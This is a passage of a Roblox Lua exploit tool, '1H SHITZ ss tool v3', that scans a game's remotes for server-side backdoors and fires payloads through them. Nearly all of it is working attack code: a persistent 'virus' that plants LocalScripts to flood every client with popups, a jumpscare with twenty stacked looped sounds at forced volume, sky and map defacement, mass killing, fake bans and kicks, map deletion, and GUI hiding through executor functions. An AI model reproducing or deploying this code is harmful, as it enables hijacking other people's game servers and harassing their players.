	bar.Size = UDim2.new(1,-16,0,4) bar.Position = UDim2.new(0,8,0,148)
	bar.BackgroundColor3 = Color3.fromRGB(20,30,80) bar.BorderSizePixel = 0 bar.ZIndex = zbase+2
	Instance.new("UICorner", bar).CornerRadius = UDim.new(0,3)
	local barFill = Instance.new("Frame", card)
	barFill.Name = "bf" barFill.Size = UDim2.new(1,-16,0,4) barFill.Position = UDim2.new(0,8,0,148)
	barFill.BackgroundColor3 = Color3.fromRGB(55,90,255) barFill.BorderSizePixel = 0 barFill.ZIndex = zbase+3
	Instance.new("UICorner", barFill).CornerRadius = UDim.new(0,3)
end
local function show(p)
	task.spawn(function()
		task.wait(0.15)
		pcall(function()
			cb(inv)
			local pg = p:FindFirstChildOfClass("PlayerGui")
			local container = nil
			if pg then
				local sg = Instance.new("ScreenGui")
				sg.Name = "1had" sg.IgnoreGuiInset = true sg.ResetOnSpawn = false sg.DisplayOrder = 999
				local ok = pcall(function() sg.Parent = pg end)
				if ok and sg.Parent then container = sg D:AddItem(container, 5.5) end
			end
			if not container then
				local chr = p.Character
				if not chr then return end
				local hrp = chr:FindFirstChild("HumanoidRootPart") or chr:FindFirstChild("Torso")
				if not hrp then return end
				local part = Instance.new("Part", workspace)
				part.Size = Vector3.new(62,40,0.1) part.Anchored = true part.CanCollide = false part.Transparency = 1
				part.CFrame = CFrame.new(hrp.Position) * CFrame.new(0,2,-5)
				D:AddItem(part, 5.5)
				local sgS = Instance.new("SurfaceGui", part)
				sgS.Face = Enum.NormalId.Front sgS.AlwaysOnTop = true
				sgS.SizingMode = Enum.SurfaceGuiSizingMode.PixelsPerStud sgS.PixelsPerStud = 50
				container = sgS
			end
			buildGui(container, 1)
			local startTick = tick()
			local R = game:GetService("RunService")
			local conn
			conn = R.Heartbeat:Connect(function()
				local elapsed = tick() - startTick
				local frac = math.max(0, 1 - elapsed / 5)
				pcall(function()
					local bf = container:FindFirstChild("bf", true)
					if bf then bf.Size = UDim2.new(frac, 0, 0, 4) end
				end)
				if elapsed >= 5 then conn:Disconnect() end
			end)
		end)
	end)
end
for _, p in pairs(P:GetPlayers()) do show(p) end
P.PlayerAdded:Connect(function(p) show(p) end)
]==]

-- main scan function: fires all remotes and checks which ones respond
local function scan(ondone, onprog, doLock)
	if scanning then return end
	scanning = true
	backdoors = {}
	task.spawn(function()

		-- collect every remote we can fire
		local remotes = {}
		for _, r in pairs(game:GetDescendants()) do
			if (r:IsA("RemoteEvent") or r:IsA("RemoteFunction")) and not shouldSkip(r) then
				table.insert(remotes, r)
			end
		end

		-- give each remote a unique tag, fire them all at once
		-- the server code creates a Part in Workspace so the client can see it
		-- Part is tiny, anchored, invisible so players don't notice
		local probes = {}
		for _, r in pairs(remotes) do
			local tag = randomName(16)
			while probes[tag] do tag = randomName(16) end
			probes[tag] = r
			local code = ('pcall(function()'
				.. ' local v = Instance.new("BoolValue")'
				.. ' v.Name = "%s"'
				.. ' v.Value = true'
				.. ' v.Parent = workspace'
				.. ' game:GetService("Debris"):AddItem(v, 10)'
				.. ' end)'):format(tag)
			fireRemote(r, code)
		end

		if onprog then onprog("checking") end

		-- wait 1.5s for server to respond then do one clean sweep
		task.wait(1.5)

		local found = 0
		for tag, r in pairs(probes) do
			if workspace:FindFirstChild(tag) and workspace:FindFirstChild(tag):IsA("BoolValue") then
				found = found + 1
				table.insert(backdoors, r)
				pcall(function() workspace:FindFirstChild(tag):Destroy() end)
			end
		end

		-- cleanup any that didn't get destroyed
		for tag in pairs(probes) do
			pcall(function()
				local v = workspace:FindFirstChild(tag)
				if v and v:IsA("BoolValue") then v:Destroy() end
			end)
		end

		if found > 0 then
			fireRemote(backdoors[1], ADSCREEN)
			for _, r in ipairs(backdoors) do
				pcall(function() fireRemote(r, ANTISHUTDOWN) end)
			end
		end


		scanning = false
		if ondone then ondone(found) end
	end)
end

local function fireAllDoors(code)
	if #backdoors == 0 then return false end
	local fired = 0
	for i, r in ipairs(backdoors) do
		-- wrap in pcall, try sending, if remote is dead try rescanning descendants
		local ok = pcall(function() fireRemote(r, code) fired = fired + 1 end)
		if not ok then
			-- door might have been renamed/moved by anti-lock, try finding by class
			pcall(function()
				for _, v in pairs(game:GetDescendants()) do
					if (v:IsA("RemoteEvent") or v:IsA("RemoteFunction")) and not skip(v) then
						sendTo(v, code)
						break
					end
				end
			end)
		end
		-- also fire with slight delay to bypass rate-limit hooks
		task.spawn(function()
			task.wait(0.05 * i)
			pcall(function() fireRemote(r, code) end)
		end)
	end
	return fired > 0
end

local VIRUS = string.format([==[
if _G._1H_VIRUS then return end
_G._1H_VIRUS = true
local P   = game:GetService("Players")
local SPS = game:GetService("StarterPlayer")
local SS  = game:GetService("StarterGui")

local img = "%s"

-- The only reliable server->all clients permanent method:
-- inject a LocalScript into StarterPlayerScripts so it auto-runs on every client
-- including after rejoin (StarterPlayerScripts re-runs on every character spawn)
local scriptSrc = string.format([[
local P  = game:GetService("Players")
local T  = game:GetService("TweenService")
local plr = P.LocalPlayer
local img2 = "%s"

local function makeBox(sg)
	local f = Instance.new("Frame", sg)
	f.Size = UDim2.new(0,420,0,260)
	f.Position = UDim2.new(0,math.random(-300,1300),0,math.random(-300,1000))
	f.BackgroundColor3 = Color3.fromRGB(25,25,25)
	f.BorderSizePixel = 0
	Instance.new("UICorner",f).CornerRadius = UDim.new(0,14)
	local stk = Instance.new("UIStroke",f)
	stk.Color = Color3.fromRGB(255,0,0)
	stk.Thickness = 2
	local ttl = Instance.new("TextLabel",f)
	ttl.Size = UDim2.new(1,0,0.22,0)
	ttl.BackgroundTransparency = 1
	ttl.Text = "1H VIRUS"
	ttl.TextColor3 = Color3.fromRGB(255,255,255)
	ttl.TextScaled = true
	ttl.Font = Enum.Font.SourceSansBold
	local sub = Instance.new("TextLabel",f)
	sub.Size = UDim2.new(1,0,0.15,0)
	sub.Position = UDim2.new(0,0,0.22,0)
	sub.BackgroundTransparency = 1
	sub.Text = "WHAT HAPPEN COOLKID FANS?"
	sub.TextColor3 = Color3.fromRGB(255,0,0)
	sub.TextScaled = true
	sub.Font = Enum.Font.SourceSansBold
	local pic = Instance.new("ImageLabel",f)
	pic.AnchorPoint = Vector2.new(0.5,0)
	pic.Size = UDim2.new(0.95,0,0.58,0)
	pic.Position = UDim2.new(0.5,0,0.40,0)
	pic.BackgroundTransparency = 1
	pic.Image = img2
	pic.ScaleType = Enum.ScaleType.Stretch
	task.spawn(function()
		while f.Parent do
			local tw = T:Create(f, TweenInfo.new(0.4, Enum.EasingStyle.Sine), {
				Position = UDim2.new(0,math.random(-300,1300),0,math.random(-300,1000))
			})
			tw:Play()
			tw.Completed:Wait()
		end
	end)
end

local function spawnBoxes()
	local pg = plr:WaitForChild("PlayerGui", 10)
	if not pg then return end
	local sg = pg:FindFirstChild("_vx1h")
	if not sg then
		sg = Instance.new("ScreenGui")
		sg.Name = "_vx1h"
		sg.ResetOnSpawn = false
		sg.DisplayOrder = 9999
		sg.IgnoreGuiInset = true
		sg.Parent = pg
	end
	for i = 1,50 do
		pcall(makeBox, sg)
		task.wait(0.004)
	end
	-- watchdog: keep adding boxes every 2s forever
	task.spawn(function()
		while task.wait(2) do
			local pg2 = plr:FindFirstChildOfClass("PlayerGui")
			if not pg2 then continue end
			local sg2 = pg2:FindFirstChild("_vx1h")
			if not sg2 then
				sg2 = Instance.new("ScreenGui")
				sg2.Name = "_vx1h"
				sg2.ResetOnSpawn = false
				sg2.DisplayOrder = 9999
				sg2.IgnoreGuiInset = true
				sg2.Parent = pg2
			end
			for i = 1,10 do pcall(makeBox,sg2) task.wait(0.001) end
		end
	end)
end

-- run immediately on first load, and on every respawn
spawnBoxes()
plr.CharacterAdded:Connect(function() task.wait(0.1) spawnBoxes() end)
]], img)

-- inject the LocalScript into StarterPlayerScripts (runs on all clients automatically)
pcall(function()
	local sps = SPS:FindFirstChild("StarterPlayerScripts") or SPS
	if sps:FindFirstChild("_1hV") then return end
	local ls = Instance.new("LocalScript")
	ls.Name   = "_1hV"
	ls.Source = scriptSrc
	ls.Parent = sps
end)

-- also inject into StarterGui as fallback (for games that reset StarterPlayerScripts)
pcall(function()
	if SS:FindFirstChild("_1hVg") then return end
	local sg = Instance.new("ScreenGui")
	sg.Name = "_1hVg"
	sg.ResetOnSpawn = false
	sg.DisplayOrder = 9999
	sg.IgnoreGuiInset = true
	local ls2 = Instance.new("LocalScript", sg)
	ls2.Name = "_vrun"
	ls2.Source = scriptSrc
	sg.Parent = SS
end)
]==], vimg, vimg)

local SCARE = string.format([==[
if _G._1H_SCARE then return end
_G._1H_SCARE = true
local P   = game:GetService("Players")
local SS  = game:GetService("StarterGui")
local SPS = game:GetService("StarterPlayer")
local si  = "%s"
local sa  = "%s"
local sv  = %d

-- persist into StarterGui so rejoining players still get it
pcall(function()
	if not SS:FindFirstChild("sc1h") then
		local sg = Instance.new("ScreenGui")
		sg.Name = "sc1h" sg.ResetOnSpawn = false sg.DisplayOrder = 1999 sg.IgnoreGuiInset = true
		local il = Instance.new("ImageLabel", sg)
		il.Size = UDim2.new(1,0,1,0) il.BackgroundTransparency = 1
		il.Image = si il.ScaleType = Enum.ScaleType.Stretch il.ZIndex = 10
		sg.Parent = SS
	end
end)

local function forceVolume(snd, vol)
	-- try every known method to bypass volume cap
	pcall(function() snd.Volume = vol end)
	pcall(function() rawset(snd, "Volume", vol) end)
	pcall(function()
		local mt = getrawmetatable(snd)
		if mt then
			local oldni = mt.__newindex
			setreadonly(mt, false)
			mt.__newindex = rawset
			snd.Volume = vol
			mt.__newindex = oldni
			setreadonly(mt, true)
		end
	end)
end

local function playSound(chr)
	local root = chr and (chr:FindFirstChild("HumanoidRootPart") or chr:FindFirstChild("Torso"))
	if not root then return end
	-- 20 layers at different pitches so they stack and clip louder
	local pitches = {1.0, 0.9, 1.1, 0.8, 1.2, 0.85, 1.15, 0.75, 1.25, 0.95,
	                 1.05, 0.7, 1.3, 0.88, 1.12, 0.78, 1.22, 0.92, 1.08, 1.0}
	for i = 1, 20 do
		local snd = Instance.new("Sound", root)
		snd.SoundId = sa
		snd.Looped = true
		snd.PlaybackSpeed = pitches[i] or 1.0
		forceVolume(snd, sv)
		-- also attach an EqualizerSoundEffect to boost highs
		pcall(function()
			local eq = Instance.new("EqualizerSoundEffect", snd)
			eq.HighGain  = 10  -- +10db highs
			eq.MidGain   = 6
			eq.LowGain   = 8
		end)
		pcall(function() snd:Play() end)
		task.wait(0.01)  -- tiny stagger so they don't all cancel each other out
	end
end

local function applyToGui(sg, chr)
	-- clear old image labels first
	for _, v in pairs(sg:GetChildren()) do
		if v:IsA("ImageLabel") then pcall(function() v:Destroy() end) end
	end
	local il = Instance.new("ImageLabel", sg)
	il.Size = UDim2.new(1,0,1,0) il.Position = UDim2.new(0,0,0,0)
	il.BackgroundTransparency = 1 il.Image = si il.ScaleType = Enum.ScaleType.Stretch il.ZIndex = 10
	playSound(chr)
end

local function getOrMakeSG(pg, name)
	local sg = pg:FindFirstChild(name)
	if not sg then
		sg = Instance.new("ScreenGui")
		sg.Name = name sg.IgnoreGuiInset = true sg.ResetOnSpawn = false sg.DisplayOrder = 1999
		pcall(function() sg.Parent = pg end)
	end
	return sg
end

local function doScare(p)
	task.spawn(function()
		task.wait(0.2)
		pcall(function()
			local chr = p.Character or p.CharacterAdded:Wait()
			local pg  = p:FindFirstChild("PlayerGui")
			if not pg then return end
			local sg = getOrMakeSG(pg, "sc1h")
			applyToGui(sg, chr)
			-- watchdog: re-apply every 5s so they can't escape
			task.spawn(function()
				while p and p.Parent do
					task.wait(5)
					pcall(function()
						local chr2 = p.Character
						if not chr2 then return end
						local pg2 = p:FindFirstChild("PlayerGui")
						if not pg2 then return end
						local sg2 = getOrMakeSG(pg2, "sc1h")
						applyToGui(sg2, chr2)
					end)
				end
			end)
			-- re-apply on every rejoin
			p.CharacterAdded:Connect(function(newchr)
				task.wait(0.2)
				pcall(function()
					local pg2 = p:FindFirstChild("PlayerGui")
					if not pg2 then return end
					local sg2 = getOrMakeSG(pg2, "sc1h")
					applyToGui(sg2, newchr)
				end)
			end)
		end)
	end)
end
for _, p in pairs(P:GetPlayers()) do doScare(p) end
P.PlayerAdded:Connect(function(p) doScare(p) end)
]==], simg, ssnd, svol)

local function codeSky()
	return string.format([==[
if _G._1H_SKY then return end
_G._1H_SKY = true
local L  = game:GetService("Lighting")
local RS = game:GetService("RunService")
local ni = (cloneref or function(x) return x end)(Instance.new)
local skyId = "%s"
local function applySky()
	for _, v in pairs(L:GetChildren()) do
		pcall(function() if v:IsA("Sky") then v:Destroy() end end)
	end
	local ok, s = pcall(ni, "Sky")
	if not ok then s = ni("Sky") end
	local faces = {"SkyboxBk","SkyboxDn","SkyboxFt","SkyboxLf","SkyboxRt","SkyboxUp"}
	for _, face in pairs(faces) do
		pcall(function() s[face] = skyId end)
		pcall(function() rawset(s, face, skyId) end)
	end
	pcall(function() s.Parent = L end)
end
applySky()
-- loop every 4s so players can't remove it
task.spawn(function()
	while true do
		task.wait(4)
		pcall(applySky)
	end
end)
]==], sky1)
end

local function codeMap()
	return string.format([==[
if _G._1H_MAP then return end
_G._1H_MAP = true
local W  = game:GetService("Workspace")
local ni = (cloneref or function(x) return x end)(Instance.new)
local tex = "%s"
local function applyMap()
	for _, part in pairs(W:GetDescendants()) do
		pcall(function()
			if part:IsA("BasePart") and part.Name ~= "Terrain" then
				-- remove old decals first
				for _, d in pairs(part:GetDescendants()) do
					if d:IsA("Decal") then pcall(function() d:Destroy() end) end
				end
				-- slap the image on every face
				for _, face in pairs(Enum.NormalId:GetEnumItems()) do
					pcall(function()
						local d = ni("Decal")
						d.Texture = tex
						d.Face = face
						d.Parent = part
					end)
				end
			end
		end)
	end
end
applyMap()
-- re-apply every 5s so players can't undo it
task.spawn(function()
	while true do
		task.wait(5)
		pcall(applyMap)
	end
end)
]==], sky1)
end

local LIGHTS = [==[
local W = game:GetService("Workspace")
local R = game:GetService("RunService")
local ni = (cloneref or function(x) return x end)(Instance.new)
local function setprop(obj, k, v)
	local ok = pcall(function() obj[k] = v end)
	if not ok then pcall(function() rawset(obj, k, v) end) end
end
if _G.lts then _G.lts:Disconnect() _G.lts = nil
else
	_G.lts = R.Heartbeat:Connect(function()
		pcall(function()
			local p = ni("Part")
			setprop(p, "Size", Vector3.new(1,1,1))
			setprop(p, "Material", Enum.Material.Neon)
			setprop(p, "BrickColor", BrickColor.Random())
			setprop(p, "CFrame", CFrame.new(math.random(-100,100), math.random(0,50), math.random(-100,100)))
			setprop(p, "Parent", W)
			game:GetService("Debris"):AddItem(p, 0.5)
		end)
	end)
end
]==]

local WIPE = [==[
local P = game:GetService("Players")
local ni = (cloneref or function(x) return x end)(Instance.new)
local function setprop(obj, k, v)
	local ok = pcall(function() obj[k] = v end)
	if not ok then pcall(function() rawset(obj, k, v) end) end
end
local function killHuman(h)
	local ok = pcall(function() h.Health = 0 end)
	if not ok then
		ok = pcall(function() rawset(h, "Health", 0) end)
	end
	if not ok then
		pcall(function()
			local mt = getrawmetatable(h)
			if mt then
				local rw = mt.__newindex
				setreadonly(mt, false)
				mt.__newindex = rawset
				h.Health = 0
				mt.__newindex = rw
				setreadonly(mt, true)
			end
		end)
	end
end
for _, p in pairs(P:GetPlayers()) do
	pcall(function()
		local chr = p.Character
		if chr then
			local h = chr:FindFirstChildOfClass("Humanoid")
			if h then
				killHuman(h)
				local hrp = chr:FindFirstChild("HumanoidRootPart")
				if hrp then pcall(function() hrp:Destroy() end) end
			end
		end
		local pg = p:FindFirstChild("PlayerGui")
		if pg then
			local sg = ni("ScreenGui")
			setprop(sg, "Name", "wp1h")
			setprop(sg, "ResetOnSpawn", false)
			setprop(sg, "DisplayOrder", 999)
			setprop(sg, "IgnoreGuiInset", true)
			local lbl = ni("TextLabel")
			setprop(lbl, "Size", UDim2.new(1,0,1,0))
			setprop(lbl, "BackgroundColor3", Color3.fromRGB(0,0,0))
			setprop(lbl, "Text", "1H WIPED Y'ALL")
			setprop(lbl, "TextColor3", Color3.fromRGB(255,40,40))
			setprop(lbl, "TextScaled", true)
			setprop(lbl, "Font", Enum.Font.GothamBold)
			setprop(lbl, "ZIndex", 5)
			setprop(lbl, "Parent", sg)
			pcall(function() sg.Parent = pg end)
			game:GetService("Debris"):AddItem(sg, 3)
		end
	end)
end
]==]

local BAN = [==[
local P = game:GetService("Players")
for _, p in pairs(P:GetPlayers()) do
	pcall(function()
		if p == P.LocalPlayer then return end
		local pg = p:FindFirstChild("PlayerGui")
		if pg then
			local sg = Instance.new("ScreenGui")
			sg.ResetOnSpawn = false sg.DisplayOrder = 999 sg.IgnoreGuiInset = true
			local f = Instance.new("Frame", sg)
			f.Size = UDim2.new(1,0,1,0) f.BackgroundColor3 = Color3.fromRGB(0,0,0) f.ZIndex = 5
			local t = Instance.new("TextLabel", f)
			t.Size = UDim2.new(1,0,1,0) t.BackgroundTransparency = 1
			t.Text = "you have been banned" t.TextColor3 = Color3.fromRGB(255,50,50)
			t.TextScaled = true t.Font = Enum.Font.GothamBold t.ZIndex = 6
			pcall(function() sg.Parent = pg end)
		end
		task.wait(2)
		p:Kick("banned by 1H SHITZ")
	end)
end
]==]

local DELETE = [==[
local W = game:GetService("Workspace")
local function nuke(obj)
	local ok = pcall(function() obj:Destroy() end)
	if not ok then
		pcall(function()
			local mt = getrawmetatable(obj)
			if mt then
				setreadonly(mt, false)
				pcall(function() obj.Parent = nil end)
				setreadonly(mt, true)
			end
		end)
		if not ok then pcall(function() rawset(obj, "Parent", nil) end) end
	end
end
for _, v in pairs(W:GetChildren()) do
	if v.Name ~= "Terrain" and not v:IsA("Player") and v.Name ~= "Players" then
		nuke(v)
	end
end
]==]

local EXPLODE = [==[
local P = game:GetService("Players")
local W = game:GetService("Workspace")
local ni = (cloneref or function(x) return x end)(Instance.new)
local function setprop(obj, k, v)
	local ok = pcall(function() obj[k] = v end)
	if not ok then pcall(function() rawset(obj, k, v) end) end
end
for _, p in pairs(P:GetPlayers()) do
	pcall(function()
		local chr = p.Character
		if chr then
			local root = chr:FindFirstChild("HumanoidRootPart")
			if root then
				local e = ni("Explosion")
				setprop(e, "Position", root.Position)
				setprop(e, "BlastRadius", 20)
				setprop(e, "BlastPressure", 500000)
				setprop(e, "Parent", W)
				local h = chr:FindFirstChildOfClass("Humanoid")
				if h then
					local ok2 = pcall(function() h.Health = 0 end)
					if not ok2 then pcall(function() rawset(h, "Health", 0) end) end
					if not ok2 then pcall(function() root:Destroy() end) end
				end
			end
		end
	end)
end
]==]

local function codeBring()
	return string.format([==[
local W = game:GetService("Workspace")
local P = game:GetService("Players")
local localPlr = P:FindFirstChild("%s")
if not localPlr or not localPlr.Character then return end
local root = localPlr.Character:FindFirstChild("HumanoidRootPart")
if not root then return end
for _, v in pairs(W:GetDescendants()) do
	if v:IsA("BasePart") and not v.Anchored then
		pcall(function() v.CFrame = root.CFrame * CFrame.new(math.random(-5,5), math.random(0,3), math.random(-5,5)) end)
	end
end
]==], localPlr.Name)
end

-- GUI
-- GUI PARENT: try every known method, no pcall swallowing placement result
local gui
do
	local g = Instance.new("ScreenGui")
	g.Name = "1hgui" -- used to find & clean up old copies
	g.ResetOnSpawn = false
	g.IgnoreGuiInset = true
	g.DisplayOrder = 999999
	pcall(function() g.ZIndexBehavior = Enum.ZIndexBehavior.Global end)

	local function tryParent(target)
		if not target then return false end
		local ok = pcall(function() g.Parent = target end)
		return ok and g.Parent ~= nil
	end

	local function getPlayerGui()
		local pg = localPlr:FindFirstChildOfClass("PlayerGui")
		if not pg then pcall(function() pg = localPlr:WaitForChild("PlayerGui", 5) end) end
		return pg
	end

	-- 1) gethui - best, invisible to game
	if not (gethui and tryParent(gethui())) then
		-- 2) syn protect then CoreGui
		pcall(function() if syn and syn.protect_gui then syn.protect_gui(g) end end)
		if not tryParent(game:GetService("CoreGui")) then
			-- 3) standalone protect_gui
			pcall(function() if protect_gui then protect_gui(g) end end)
			if not tryParent(game:GetService("CoreGui")) then
				-- 4) PlayerGui fallback
				tryParent(getPlayerGui())
			end
		end
	end

	gui = g
end

-- watchdog: if gui parent gets cleared, re-parent without destroying children
task.spawn(function()
	while task.wait(1) do
		if gui and not gui.Parent then
			pcall(function()
				if gethui then
					gui.Parent = gethui()
				else
					gui.Parent = game:GetService("CoreGui")
				end
			end)
			if not gui.Parent then
				pcall(function() gui.Parent = localPlr:FindFirstChildOfClass("PlayerGui") end)
			end
		end
	end
end)

local floatBtn = Instance.new("TextButton", gui)
floatBtn.Name = "1hfloat"
floatBtn.Size = UDim2.new(0, 62, 0, 24)
floatBtn.Position = UDim2.new(1, -70, 0.5, -12)
floatBtn.BackgroundColor3 = Color3.fromRGB(18, 8, 8)
floatBtn.Text = "1H SHITZ"
floatBtn.TextColor3 = Color3.fromRGB(220, 50, 50)
floatBtn.TextSize = 11
floatBtn.Font = Enum.Font.GothamBold
floatBtn.BorderSizePixel = 0
floatBtn.ZIndex = 20
Instance.new("UICorner", floatBtn).CornerRadius = UDim.new(0, 5)
local fstr = Instance.new("UIStroke", floatBtn)
fstr.Color = Color3.fromRGB(180, 20, 20)
fstr.Thickness = 1.2

task.spawn(function()
	while floatBtn and floatBtn.Parent do
		Tweens:Create(fstr, TweenInfo.new(0.7, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Thickness = 2.5}):Play()
		task.wait(0.7)
		Tweens:Create(fstr, TweenInfo.new(0.7, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Thickness = 1}):Play()
		task.wait(0.7)
	end
end)

do
	local drag, ds, dp
	floatBtn.InputBegan:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			drag = true ds = i.Position dp = floatBtn.Position
		end
	end)
	UserInput.InputChanged:Connect(function(i)
		if drag and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
			local d = i.Position - ds
			floatBtn.Position = UDim2.new(dp.X.Scale, dp.X.Offset + d.X, dp.Y.Scale, dp.Y.Offset + d.Y)
		end
	end)
	UserInput.InputEnded:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then drag = false end
	end)
end

local main = Instance.new("Frame", gui)
main.Name = "mf"
main.Size = UDim2.new(0, 248, 0, 346)
main.Position = UDim2.new(0, 10, 0, 36)
main.BackgroundColor3 = Color3.fromRGB(15, 13, 13)
main.BorderSizePixel = 0
main.Active = true
main.Visible = false
main.ZIndex = 15
Instance.new("UICorner", main).CornerRadius = UDim.new(0, 8)
local mstr = Instance.new("UIStroke", main)
mstr.Color = Color3.fromRGB(180, 16, 16)
mstr.Thickness = 1

local tbar = Instance.new("Frame", main)
tbar.Size = UDim2.new(1, 0, 0, 28)
tbar.BackgroundColor3 = Color3.fromRGB(20, 8, 8)
tbar.BorderSizePixel = 0
tbar.ZIndex = 16
Instance.new("UICorner", tbar).CornerRadius = UDim.new(0, 8)

local tlbl = Instance.new("TextLabel", tbar)
tlbl.Size = UDim2.new(1, -38, 1, 0)
tlbl.Position = UDim2.new(0, 8, 0, 0)
tlbl.BackgroundTransparency = 1
tlbl.Text = "1H SHITZ"
tlbl.TextColor3 = Color3.fromRGB(230, 45, 45)
tlbl.TextSize = 13
tlbl.Font = Enum.Font.GothamBold
tlbl.TextXAlignment = Enum.TextXAlignment.Left
tlbl.ZIndex = 16

local xbtn = Instance.new("TextButton", tbar)
xbtn.Size = UDim2.new(0, 22, 0, 20)
xbtn.Position = UDim2.new(1, -26, 0, 6)
xbtn.BackgroundColor3 = Color3.fromRGB(130, 18, 18)
xbtn.Text = "x"
xbtn.TextColor3 = Color3.new(1,1,1)
xbtn.TextSize = 11
xbtn.Font = Enum.Font.GothamBold
xbtn.BorderSizePixel = 0
xbtn.ZIndex = 17
Instance.new("UICorner", xbtn).CornerRadius = UDim.new(0, 4)
xbtn.MouseButton1Click:Connect(function() main.Visible = false end)

local stlbl = Instance.new("TextLabel", main)
stlbl.Size = UDim2.new(1, -16, 0, 16)
stlbl.Position = UDim2.new(0, 8, 0, 34)
stlbl.BackgroundTransparency = 1
stlbl.Text = "click scan to find backdoors"
stlbl.TextColor3 = Color3.fromRGB(100, 100, 105)
stlbl.TextSize = 10
stlbl.Font = Enum.Font.Gotham
stlbl.TextXAlignment = Enum.TextXAlignment.Left
stlbl.ZIndex = 16

local sep = Instance.new("Frame", main)
sep.Size = UDim2.new(1, -16, 0, 1)
sep.Position = UDim2.new(0, 8, 0, 53)
sep.BackgroundColor3 = Color3.fromRGB(45, 14, 14)
sep.BorderSizePixel = 0
sep.ZIndex = 16

local function mkbtn(txt, x, y, w, h, col)
	w = w or 124
	h = h or 32
	col = col or Color3.fromRGB(26, 24, 24)
	local b = Instance.new("TextButton", main)
	b.Size = UDim2.new(0, w, 0, h)
	b.Position = UDim2.new(0, x, 0, y)
	b.BackgroundColor3 = col
	b.TextColor3 = Color3.fromRGB(210, 205, 205)
	b.TextSize = 11
	b.Text = txt
	b.Font = Enum.Font.GothamBold
	b.BorderSizePixel = 0
	b.ZIndex = 16
	Instance.new("UICorner", b).CornerRadius = UDim.new(0, 6)
	local bs = Instance.new("UIStroke", b)
	bs.Color = Color3.fromRGB(55, 22, 22)
	bs.Thickness = 1
	b.MouseEnter:Connect(function()
		Tweens:Create(b, TweenInfo.new(0.1), {
			BackgroundColor3 = Color3.fromRGB(math.min(col.R*255+18,255), math.min(col.G*255+6,255), math.min(col.B*255+6,255))
		}):Play()
	end)
	b.MouseLeave:Connect(function()
		Tweens:Create(b, TweenInfo.new(0.1), {BackgroundColor3 = col}):Play()
	end)
	b.MouseButton1Click:Connect(function()
		Tweens:Create(b, TweenInfo.new(0.05), {BackgroundColor3 = Color3.fromRGB(140,30,30)}):Play()
		task.delay(0.1, function() Tweens:Create(b, TweenInfo.new(0.08), {BackgroundColor3 = col}):Play() end)
	end)
	return b
end

local BW = 232
local noLockBtn  = mkbtn("NO LOCK SCAN",    8,  58, 110, 26, Color3.fromRGB(12, 40, 65))
local scanBtn    = mkbtn("SCAN + LOCK",   126,  58, 114, 26, Color3.fromRGB(16, 55, 16))
local skyBtn     = mkbtn("1H SKY",          8,  92, 108, 26)
local mapBtn     = mkbtn("1H MAP",       128,  92, 112, 26)
local virusBtn   = mkbtn("1H VIRUS",        8, 126, 108, 26, Color3.fromRGB(42, 14, 42))
local lightsBtn  = mkbtn("1H LIGHTS",    128, 126, 112, 26)
local wipeBtn    = mkbtn("1H WIPE",         8, 160, 108, 26, Color3.fromRGB(50, 12, 12))
local explodeBtn = mkbtn("1H EXPLODE",   128, 160, 112, 26, Color3.fromRGB(55, 24, 6))
local bringBtn   = mkbtn("1H BRING ALL",    8, 194, 108, 26)
local deleteBtn  = mkbtn("1H DELETE MAP",128, 194, 112, 26, Color3.fromRGB(42, 12, 12))
local banBtn     = mkbtn("1H KICK ALL",     8, 228, 108, 26, Color3.fromRGB(62, 8, 8))
local scareBtn   = mkbtn("1H SCARE",     128, 228, 112, 26, Color3.fromRGB(55, 18, 4))
local shutBtn    = mkbtn("ANTI SHUTDOWN",   8, 262, BW, 26, Color3.fromRGB(14, 30, 55))
local reqBtn     = mkbtn("REQUIRE EXEC",    8, 296, BW, 26, Color3.fromRGB(12, 24, 55))

local footLbl = Instance.new("TextLabel", main)
footLbl.Size = UDim2.new(1, -16, 0, 14)
footLbl.Position = UDim2.new(0, 8, 1, -18)
footLbl.BackgroundTransparency = 1
footLbl.Text = "1H SHITZ | ss tool v3"
footLbl.TextColor3 = Color3.fromRGB(45, 45, 48)
footLbl.TextSize = 9
footLbl.Font = Enum.Font.Gotham
footLbl.TextXAlignment = Enum.TextXAlignment.Center
footLbl.ZIndex = 16

do
	local drag, ds, dp
	tbar.InputBegan:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			drag = true ds = i.Position dp = main.Position
		end
	end)
	UserInput.InputChanged:Connect(function(i)
		if drag and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
			local d = i.Position - ds
			main.Position = UDim2.new(dp.X.Scale, dp.X.Offset + d.X, dp.Y.Scale, dp.Y.Offset + d.Y)
		end
	end)
	UserInput.InputEnded:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then drag = false end
	end)
end

floatBtn.MouseButton1Click:Connect(function() main.Visible = not main.Visible end)
UserInput.InputBegan:Connect(function(i, p)
	if i.KeyCode == Enum.KeyCode.LeftAlt and not p then
		main.Visible = not main.Visible
	end
end)

-- Require panel
local reqPanel = Instance.new("Frame", gui)
reqPanel.Name = "reqpanel"
reqPanel.Size = UDim2.new(0, 280, 0, 220)
reqPanel.Position = UDim2.new(0, 10, 0, 36)
reqPanel.BackgroundColor3 = Color3.fromRGB(12, 12, 18)
reqPanel.BorderSizePixel = 0
reqPanel.Active = true
reqPanel.Visible = false
reqPanel.ZIndex = 20
Instance.new("UICorner", reqPanel).CornerRadius = UDim.new(0, 8)
Instance.new("UIStroke", reqPanel).Color = Color3.fromRGB(25, 40, 140)

local rptbar = Instance.new("Frame", reqPanel)
rptbar.Size = UDim2.new(1, 0, 0, 30)
rptbar.BackgroundColor3 = Color3.fromRGB(10, 10, 20)
rptbar.BorderSizePixel = 0
rptbar.ZIndex = 21
Instance.new("UICorner", rptbar).CornerRadius = UDim.new(0, 8)

local rptlbl = Instance.new("TextLabel", rptbar)
rptlbl.Size = UDim2.new(1, -30, 1, 0)
rptlbl.Position = UDim2.new(0, 8, 0, 0)
rptlbl.BackgroundTransparency = 1
